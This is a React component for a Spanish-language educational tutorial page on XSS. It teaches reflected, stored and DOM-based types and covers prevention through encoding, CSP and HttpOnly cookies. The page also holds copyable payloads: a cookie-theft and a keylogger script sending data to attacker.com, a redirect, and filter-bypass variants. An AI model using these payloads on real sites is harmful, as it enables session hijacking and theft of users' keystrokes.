// frontend/src/components/Hackademy/pages/XSS.jsx
import React, { useState } from 'react';
import './pages.css';

const XSS = () => {
  const [copied, setCopied] = useState('');

  const handleCopy = (text, id) => {
    navigator.clipboard.writeText(text);
    setCopied(id);
    setTimeout(() => setCopied(''), 2000);
  };

  return (
    <div className="tutorial-page">
      {/* Header */}
      <header className="tutorial-header">
        <div className="breadcrumb">
          <a href="/hackademy">Hackademy</a> &gt; Web &gt; XSS
        </div>
        <h1 className="tutorial-title">XSS Cross-Site Scripting</h1>
        <p className="tutorial-subtitle">
          Explotación de vulnerabilidades XSS: reflejado, almacenado y DOM-based
        </p>
        <div className="tutorial-meta">
          <span>🕒 18 min lectura</span>
          <span>👤 @y3rm4n</span>
          <span>🏷️ Web, JavaScript, Hacking</span>
        </div>
      </header>

      {/* Contenido principal */}
      <main className="tutorial-content">
        
        <div className="warning-box">
          <strong>⚠️ ADVERTENCIA LEGAL:</strong> Solo prueba vulnerabilidades XSS en sistemas 
          que tengas permiso explícito para testear (CTFs, laboratorios autorizados, etc.).
        </div>

        {/* METÁFORA INICIAL - PARA FACILITAR LA COMPRENSIÓN */}
        <h2>🧠 Entendiendo XSS con una metáfora</h2>
        <p>
          Imagina que tienes un <strong>tablón de anuncios</strong> en una oficina donde los empleados pueden dejar notas. 
          Normalmente, la gente escribe mensajes normales como <strong>"Hoy hay reunión a las 3pm"</strong>.
        </p>
        <p>
          Pero un día, un empleado malicioso escribe una nota que dice: 
          <strong>"Por favor, todos los que lean esto, escriban sus contraseñas en este papel y déjenlo aquí"</strong>. 
          Como los empleados confían en el tablón de anuncios, siguen la instrucción y dejan sus contraseñas.
        </p>
        <p>
          El problema no es el tablón en sí, sino que <strong>permite que las notas contengan instrucciones </strong> 
          que otros empleados van a ejecutar. Si el tablón solo permitiera mensajes de texto sin formato, 
          esto no pasaría.
        </p>
        <p>
          Eso es exactamente XSS: la aplicación web muestra contenido que incluye <strong>instrucciones (JavaScript) </strong> 
          que el navegador de la víctima ejecuta. El <strong>tablón es la página web</strong>, los <strong>empleados son los usuarios</strong>, 
          y las <strong>instrucciones maliciosas son el código JavaScript inyectado</strong>.
        </p>

        <div className="note-box">
          <strong>📌 Relación metáfora - realidad:</strong>
          <ul style={{ marginTop: '0.5rem' }}>
            <li><strong>Tablón de anuncios</strong> → Página web vulnerable</li>
            <li><strong>Empleado malicioso</strong> → Atacante que inyecta código</li>
            <li><strong>Nota con instrucciones</strong> → Payload XSS (código JavaScript)</li>
            <li><strong>Empleados que leen y ejecutan</strong> → Víctimas que visitan la página</li>
            <li><strong>"Escriban sus contraseñas"</strong> → Robo de cookies, keylogging, etc.</li>
            <li><strong>Tablón que permite instrucciones</strong> → Aplicación que no sanitiza entradas</li>
            <li><strong>Mensaje de texto sin formato</strong> → Contenido seguro y sanitizado</li>
          </ul>
        </div>

        <h2>¿Qué es XSS (Cross-Site Scripting)?</h2>
        <p>
          XSS es una vulnerabilidad de seguridad web que permite a un atacante inyectar 
          código JavaScript malicioso en páginas web que otros usuarios visitan. 
          Este código se ejecuta en el navegador de la víctima.
        </p>

        <p>
          XSS ocupa el <strong>puesto #3 en OWASP Top 10 2021</strong> y es una de las 
          vulnerabilidades web más comunes y peligrosas.
        </p>

        <div className="note-box">
          <strong>🎯 Impacto:</strong> Un ataque XSS exitoso puede permitir:
          <ul>
            <li>Robo de cookies de sesión</li>
            <li>Keylogging (registro de teclas)</li>
            <li>Redirección a sitios maliciosos</li>
            <li>Defacement (modificación de páginas)</li>
            <li>Ejecución de acciones en nombre del usuario</li>
          </ul>
        </div>

        <h2>Tipos de XSS</h2>
        
        <div className="tutorial-table">
          <table>
            <thead>
              <tr>
                <th>Tipo</th>
                <th>Descripción</th>
                <th>Persistencia</th>
                <th>Dificultad</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td><strong>Reflejado (Reflected)</strong></td>
                <td>El payload viaja en la solicitud y se refleja en la respuesta</td>
                <td>No persistente</td>
                <td>Fácil</td>
              </tr>
              <tr>
                <td><strong>Almacenado (Stored)</strong></td>
                <td>El payload se guarda en la base de datos y se muestra a múltiples usuarios</td>
                <td>Persistente</td>
                <td>Media</td>
              </tr>
              <tr>
                <td><strong>DOM-based</strong></td>
                <td>La vulnerabilidad está en el código JavaScript del cliente</td>
                <td>No persistente</td>
                <td>Difícil</td>
              </tr>
            </tbody>
          </table>
        </div>

        <h2>XSS Reflejado (Reflected)</h2>
        <p>El payload se incluye en la URL o parámetros y se refleja directamente:</p>
        
        <div className="code-block">
          <div className="code-header">
            <span>Ejemplo de búsqueda vulnerable</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`http://vulnerable.com/search?q=<script>alert(1)</script>`, 'code1')}
            >
              {copied === 'code1' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`http://vulnerable.com/search?q=<script>alert(1)</script>`}
          </code></pre>
        </div>

        <h3>Payloads básicos para Reflected XSS</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Payloads básicos</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`<script>alert('XSS')</script>\n<img src=x onerror=alert(1)>\n<svg onload=alert(1)>`, 'code2')}
            >
              {copied === 'code2' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`<script>alert('XSS')</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>`}
          </code></pre>
        </div>

        <h2>XSS Almacenado (Stored)</h2>
        <p>El payload se guarda en la base de datos y afecta a todos los usuarios:</p>
        
        <div className="code-block">
          <div className="code-header">
            <span>Ejemplo en campo de comentarios</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`Comentario: <script>stealCookies()</script>`, 'code3')}
            >
              {copied === 'code3' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`Comentario: <script>stealCookies()</script>`}
          </code></pre>
        </div>

        <div className="tip-box">
          <strong>💡 Stored XSS es más peligroso:</strong> Afecta a todos los usuarios que 
          visiten la página infectada, no solo al que hace clic en un enlace.
        </div>

        <h2>XSS DOM-based</h2>
        <p>La vulnerabilidad está en cómo JavaScript manipula el DOM:</p>
        
        <div className="code-block">
          <div className="code-header">
            <span>Código JavaScript vulnerable</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`document.write("<h1>" + location.hash.substring(1) + "</h1>");`, 'code4')}
            >
              {copied === 'code4' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`document.write("<h1>" + location.hash.substring(1) + "</h1>");`}
          </code></pre>
        </div>

        <p>Payload de explotación:</p>
        
        <div className="code-block">
          <div className="code-header">
            <span>URL con payload DOM-based</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`http://vulnerable.com/page.html#<img src=x onerror=alert(1)>`, 'code5')}
            >
              {copied === 'code5' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`http://vulnerable.com/page.html#<img src=x onerror=alert(1)>`}
          </code></pre>
        </div>

        <h2>Payloads Avanzados de XSS</h2>
        
        <div className="code-block">
          <div className="code-header">
            <span>Robo de cookies</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`<script>fetch('https://attacker.com/steal?cookie='+document.cookie)</script>`, 'code6')}
            >
              {copied === 'code6' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`<script>fetch('https://attacker.com/steal?cookie='+document.cookie)</script>`}
          </code></pre>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>Keylogger básico</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`<script>document.onkeypress=function(e){fetch('https://attacker.com/log?key='+e.key)}</script>`, 'code7')}
            >
              {copied === 'code7' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`<script>document.onkeypress=function(e){fetch('https://attacker.com/log?key='+e.key)}</script>`}
          </code></pre>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>Redirección</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`<script>window.location='https://malicious.com'</script>`, 'code8')}
            >
              {copied === 'code8' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`<script>window.location='https://malicious.com'</script>`}
          </code></pre>
        </div>

        <h2>Bypass de Filtros y WAFs</h2>
        <p>Cuando hay filtros básicos, podemos usar técnicas de evasión:</p>
        
        <div className="code-block">
          <div className="code-header">
            <span>Bypass con mayúsculas/minúsculas</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`<ScRiPt>alert(1)</ScRiPt>`, 'code9')}
            >
              {copied === 'code9' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`<ScRiPt>alert(1)</ScRiPt>`}
          </code></pre>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>Bypass con encoding</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>`, 'code10')}
            >
              {copied === 'code10' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>`}
          </code></pre>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>Bypass con JavaScript pseudo-protocol</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`javascript:alert(1)`, 'code11')}
            >
              {copied === 'code11' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`javascript:alert(1)`}
          </code></pre>
        </div>

        <h2>Herramientas para Detectar y Explotar XSS</h2>
        <ul>
          <li>
            <strong>Burp Suite</strong> - Interceptar y modificar peticiones
          </li>
          <li>
            <strong>XSStrike</strong> - Detector y explotador avanzado
            <div className="code-block">
              <div className="code-header">
                <span>Uso básico de XSStrike</span>
                <button 
                  className="copy-button"
                  onClick={() => handleCopy(`python3 xsstrike.py -u "http://vulnerable.com/search?q=test"`, 'code12')}
                >
                  {copied === 'code12' ? '✅ Copiado!' : '📋 Copiar'}
                </button>
              </div>
              <pre><code>
{`python3 xsstrike.py -u "http://vulnerable.com/search?q=test"`}
              </code></pre>
            </div>
          </li>
          <li>
            <strong>XSSer</strong> - Framework automatizado
          </li>
          <li>
            <strong>BeEF (Browser Exploitation Framework)</strong> - Para post-explotación
          </li>
          <li>
            <strong>DOMinator</strong> - Especializado en DOM-based XSS
          </li>
        </ul>

        <h2>Cómo Prevenir XSS</h2>
        
        <div className="note-box">
          <strong>🚫 REGLA DE ORO:</strong> Nunca confíes en datos de usuario. 
          Siempre valida, sanitiza y escapa.
        </div>

        <h3>1. Output Encoding (HTML Entities)</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>PHP - htmlspecialchars()</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`echo htmlspecialchars($user_input, ENT_QUOTES, 'UTF-8');`, 'code13')}
            >
              {copied === 'code13' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`echo htmlspecialchars($user_input, ENT_QUOTES, 'UTF-8');`}
          </code></pre>
        </div>

        <h3>2. Content Security Policy (CSP)</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Header CSP estricto</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`Content-Security-Policy: default-src 'self'; script-src 'self' https://trusted.cdn.com;`, 'code14')}
            >
              {copied === 'code14' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`Content-Security-Policy: default-src 'self'; script-src 'self' https://trusted.cdn.com;`}
          </code></pre>
        </div>

        <h3>3. HttpOnly y Secure Flags en Cookies</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Cookie segura en PHP</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`setcookie('session', $token, ['httponly' => true, 'secure' => true, 'samesite' => 'Strict']);`, 'code15')}
            >
              {copied === 'code15' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`setcookie('session', $token, ['httponly' => true, 'secure' => true, 'samesite' => 'Strict']);`}
          </code></pre>
        </div>

        <h3>4. Validación de Input</h3>
        <ul>
          <li>Validar tipo de datos esperado</li>
          <li>Longitud máxima permitida</li>
          <li>Caracteres permitidos (whitelist)</li>
          <li>Usar librerías como DOMPurify para HTML</li>
        </ul>

        <h2>Laboratorios de Práctica</h2>
        <p>Practica XSS en entornos seguros:</p>
        <ul>
          <li>
            <a href="https://portswigger.net/web-security/cross-site-scripting" target="_blank" rel="noopener noreferrer">
              PortSwigger XSS Labs
            </a> - Los mejores laboratorios
          </li>
          <li>
            <a href="https://xss-game.appspot.com/" target="_blank" rel="noopener noreferrer">
              Google XSS Game
            </a> - Juego interactivo
          </li>
          <li>
            <a href="https://github.com/ajinabraham/OWASP-Xenotix-XSS-Exploitation-Framework" target="_blank" rel="noopener noreferrer">
              Xenotix XSS Framework
            </a> - Entorno de pruebas
          </li>
          <li>
            <a href="https://alf.nu/alert1" target="_blank" rel="noopener noreferrer">
              alert(1) to win
            </a> - Retos de XSS
          </li>
        </ul>

        <div className="tip-box">
          <strong>✅ Checklist de Prevención:</strong>
          <ul>
            <li>Implementa CSP (Content Security Policy)</li>
            <li>Usa HttpOnly y Secure flags en cookies</li>
            <li>Escapa TODAS las salidas (output encoding)</li>
            <li>Valida y sanitiza TODAS las entradas</li>
            <li>Usa DOMPurify para contenido HTML dinámico</li>
            <li>Realiza pentesting regularmente</li>
            <li>Educa a desarrolladores sobre XSS</li>
          </ul>
        </div>

        <h2>Payloads Comunes de Referencia</h2>
        
        <div className="code-block">
          <div className="code-header">
            <span>Colección de payloads XSS</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`<script>alert(document.domain)</script>\n<img src=x onerror=alert(1)>\n<svg onload=alert(1)>\n<body onload=alert(1)>\n<input onfocus=alert(1) autofocus>\n<iframe src=javascript:alert(1)>\n<a href=javascript:alert(1)>click</a>`, 'code16')}
            >
              {copied === 'code16' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`<script>alert(document.domain)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<iframe src=javascript:alert(1)>
<a href=javascript:alert(1)>click</a>`}
          </code></pre>
        </div>

        <h2>Recursos Adicionales</h2>
        <ul>
          <li>
            <a href="https://owasp.org/www-community/attacks/xss/" target="_blank" rel="noopener noreferrer">
              OWASP XSS Guide
            </a>
          </li>
          <li>
            <a href="https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener noreferrer">
              OWASP XSS Prevention Cheat Sheet
            </a>
          </li>
          <li>
            <a href="https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection" target="_blank" rel="noopener noreferrer">
              PayloadsAllTheThings XSS
            </a>
          </li>
          <li>
            <a href="https://portswigger.net/research/dom-based-cookie-manipulation" target="_blank" rel="noopener noreferrer">
              DOM-based Cookie Manipulation
            </a>
          </li>
        </ul>

      </main>

      {/* Navegación */}
      <footer className="tutorial-navigation">
        <a href="/hackademy/sql" className="nav-button prev">
          ← SQL Injection
        </a>
        <a href="/hackademy/hydra" className="nav-button next">
          Fuerza Bruta con Hydra →
        </a>
      </footer>
    </div>
  );
};

export default XSS;